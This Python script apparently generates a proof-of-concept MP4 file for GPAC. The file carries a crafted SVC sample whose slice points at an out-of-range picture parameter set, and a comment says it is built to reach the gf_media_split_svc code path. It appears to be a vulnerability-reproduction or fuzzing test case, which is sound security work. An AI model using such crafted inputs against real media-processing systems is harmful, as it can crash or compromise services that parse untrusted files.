#!/usr/bin/env python3
import hashlib
import struct
import sys
from pathlib import Path


def u8(v):
    return struct.pack(">B", v)


def u16(v):
    return struct.pack(">H", v)


def u32(v):
    return struct.pack(">I", v)


def s16(v):
    return struct.pack(">h", v)


def box(name, payload):
    return u32(8 + len(payload)) + name.encode("ascii") + payload


def fullbox(name, version, flags, payload):
    return box(name, u8(version) + flags.to_bytes(3, "big") + payload)


def eg_bits(value):
    code_num = value + 1
    bits = bin(code_num)[2:]
    return "0" * (len(bits) - 1) + bits


def seg_bits(value):
    if value <= 0:
        return eg_bits(-2 * value)
    return eg_bits(2 * value - 1)


def bits_to_bytes(bits):
    bits += "1"
    bits += "0" * ((8 - len(bits) % 8) % 8)
    return int(bits, 2).to_bytes(len(bits) // 8, "big")


def make_minimal_sps(nal_type):
    bits = ""
    bits += f"{66:08b}"      # profile_idc: Baseline
    bits += f"{0:08b}"       # profile_compatibility
    bits += f"{10:08b}"      # level_idc
    bits += eg_bits(0)       # seq_parameter_set_id
    bits += eg_bits(0)       # log2_max_frame_num_minus4
    bits += eg_bits(0)       # pic_order_cnt_type
    bits += eg_bits(0)       # log2_max_pic_order_cnt_lsb_minus4
    bits += eg_bits(1)       # max_num_ref_frames
    bits += "0"              # gaps_in_frame_num_value_allowed_flag
    bits += eg_bits(0)       # pic_width_in_mbs_minus1
    bits += eg_bits(0)       # pic_height_in_map_units_minus1
    bits += "1"              # frame_mbs_only_flag
    bits += "1"              # direct_8x8_inference_flag
    bits += "0"              # frame_cropping_flag
    bits += "0"              # vui_parameters_present_flag
    return bytes([0x60 | nal_type]) + bits_to_bytes(bits)


def make_minimal_pps():
    bits = ""
    bits += eg_bits(0)       # pic_parameter_set_id
    bits += eg_bits(0)       # seq_parameter_set_id
    bits += "0"              # entropy_coding_mode_flag
    bits += "0"              # pic_order_present
    bits += eg_bits(0)       # num_slice_groups_minus1
    bits += eg_bits(0)       # num_ref_idx_l0_default_active_minus1
    bits += eg_bits(0)       # num_ref_idx_l1_default_active_minus1
    bits += "0"              # weighted_pred_flag
    bits += "00"             # weighted_bipred_idc
    bits += seg_bits(0)      # pic_init_qp_minus26
    bits += seg_bits(0)      # pic_init_qs_minus26
    bits += seg_bits(0)      # chroma_qp_index_offset
    bits += "1"              # deblocking_filter_control_present_flag
    bits += "0"              # constrained_intra_pred_flag
    bits += "0"              # redundant_pic_cnt_present_flag
    return bytes([0x68]) + bits_to_bytes(bits)


def make_svc_slice_with_bad_pps():
    nal_header = bytes([0x74])
    svc_ext = bytes([0x80, 0x00, 0x0f])
    slice_bits = eg_bits(0) + eg_bits(0) + eg_bits(255)
    return nal_header + svc_ext + bits_to_bytes(slice_bits)


def make_mp4(path):
    # These parameter sets are intentionally tiny but parseable by GPAC's AVC
    # parser. Keeping both an AVC SPS and a subset SPS in svcC avoids the
    # single-SPS SVC-only early return in gf_media_split_svc.
    avc_sps = make_minimal_sps(7)
    subset_sps = make_minimal_sps(15)
    pps = make_minimal_pps()
    svcc_payload = (
        bytes([1, 66, 0, 10])
        + bytes([0xFF])
        + bytes([0xE2])
        + u16(len(avc_sps))
        + avc_sps
        + u16(len(subset_sps))
        + subset_sps
        + bytes([1])
        + u16(len(pps))
        + pps
    )
    svcc = box("svcC", svcc_payload)

    sample_entry = (
        b"\x00" * 6
        + u16(1)
        + b"\x00" * 16
        + u16(16)
        + u16(16)
        + u32(0x00480000)
        + u32(0x00480000)
        + u32(0)
        + u16(1)
        + bytes([0])
        + b"\x00" * 31
        + u16(0x0018)
        + s16(-1)
        + svcc
    )
    stsd = fullbox("stsd", 0, 0, u32(1) + box("svc1", sample_entry))
    stts = fullbox("stts", 0, 0, u32(1) + u32(1) + u32(1000))
    stsc = fullbox("stsc", 0, 0, u32(1) + u32(1) + u32(1) + u32(1))

    sample_nal = make_svc_slice_with_bad_pps()
    sample = u32(len(sample_nal)) + sample_nal
    stsz = fullbox("stsz", 0, 0, u32(0) + u32(1) + u32(len(sample)))
    stco_payload = u32(1) + u32(0)
    stco = fullbox("stco", 0, 0, stco_payload)
    stbl = box("stbl", stsd + stts + stsc + stsz + stco)

    url = fullbox("url ", 0, 1, b"")
    dref = fullbox("dref", 0, 0, u32(1) + url)
    dinf = box("dinf", dref)
    vmhd = fullbox("vmhd", 0, 1, u16(0) + u16(0) + u16(0) + u16(0))
    minf = box("minf", vmhd + dinf + stbl)
    hdlr = fullbox("hdlr", 0, 0, u32(0) + b"vide" + b"\x00" * 12 + b"VideoHandler\x00")
    mdhd = fullbox("mdhd", 0, 0, u32(0) + u32(0) + u32(1000) + u32(1000) + u16(0x55C4) + u16(0))
    mdia = box("mdia", mdhd + hdlr + minf)

    matrix = u32(0x00010000) + u32(0) + u32(0) + u32(0) + u32(0x00010000) + u32(0) + u32(0) + u32(0) + u32(0x40000000)
    tkhd = fullbox(
        "tkhd",
        0,
        7,
        u32(0)
        + u32(0)
        + u32(1)
        + u32(0)
        + u32(1000)
        + b"\x00" * 8
        + u16(0)
        + u16(0)
        + u16(0)
        + u16(0)
        + matrix
        + u32(16 << 16)
        + u32(16 << 16),
    )
    trak = box("trak", tkhd + mdia)
    mvhd = fullbox(
        "mvhd",
        0,
        0,
        u32(0)
        + u32(0)
        + u32(1000)
        + u32(1000)
        + u32(0x00010000)
        + u16(0x0100)
        + u16(0)
        + b"\x00" * 8
        + matrix
        + b"\x00" * 24
        + u32(2),
    )
    moov_without_offset = box("moov", mvhd + trak)
    ftyp = box("ftyp", b"isom" + u32(0) + b"isomiso2avc1mp41")
    mdat = box("mdat", sample)
    sample_offset = len(ftyp) + len(moov_without_offset) + 8

    stco = fullbox("stco", 0, 0, u32(1) + u32(sample_offset))
    stbl = box("stbl", stsd + stts + stsc + stsz + stco)
    minf = box("minf", vmhd + dinf + stbl)
    mdia = box("mdia", mdhd + hdlr + minf)
    trak = box("trak", tkhd + mdia)
    moov = box("moov", mvhd + trak)
    data = ftyp + moov + mdat
    path.write_bytes(data)
    print(f"wrote {path}")
    print(f"sha256 {hashlib.sha256(data).hexdigest()}")
    print(f"sample_offset {sample_offset}")
    print(f"sample_size {len(sample)}")


if __name__ == "__main__":
    out = Path(sys.argv[1]) if len(sys.argv) > 1 else Path("case024_svc_bad_pps.mp4")
    make_mp4(out)
